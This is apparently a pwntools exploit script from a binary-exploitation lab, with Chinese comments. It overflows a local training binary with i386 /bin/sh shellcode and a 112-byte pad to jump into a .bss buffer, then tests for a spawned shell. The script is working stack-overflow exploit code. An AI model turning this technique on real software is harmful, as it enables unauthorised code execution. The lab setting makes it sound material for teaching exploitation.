#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

from pwn import ELF, asm, context, p32, process, shellcraft

context(arch="i386", os="linux", log_level="error")

BIN = "/root/lab2/targets/ex2a/ret2shellcode"
elf = ELF(BIN, checksec=False)
buf2 = elf.symbols["buf2"]
sc = asm(shellcraft.i386.linux.sh())
print(f"[*] buf2 = {buf2:#x}")
print(f"[*] shellcode {len(sc)} 字节: {sc.hex()}")

PAD = 112  # 先按参考 exp 的长度试


def attempt(target: int, tag: str) -> None:
    p = process(BIN)
    p.recvuntil(b"!!!\n")
    p.sendline(sc.ljust(PAD, b"A") + p32(target))
    p.sendline(b"echo HIT_" + tag.encode() + b"_$((6*7))")
    try:
        out = p.recvuntil(b"_42", timeout=3)
        got = b"_42" in out
    except Exception:
        got = False
    try:
        p.sendline(b"exit")
        out2 = p.recvall(timeout=2)
    except Exception:
        out2 = b""
    p.close()
    sig = p.poll()
    print(f"    target={target:#x} ({tag}): 命中={got}  poll={sig}")
    if out2:
        print(f"      尾部输出: {out2[:120]!r}")


print("\n[1] 跳到 buf2 (.bss, 段权限 RW)")
attempt(buf2, "bss")

print("\n[2] 跳到栈上的 buf（地址从 gdb 拿不到固定值，这里仅验证栈是否可执行）")
print("    （跳过：无地址泄露，ASLR=2 下栈地址不可预知）")
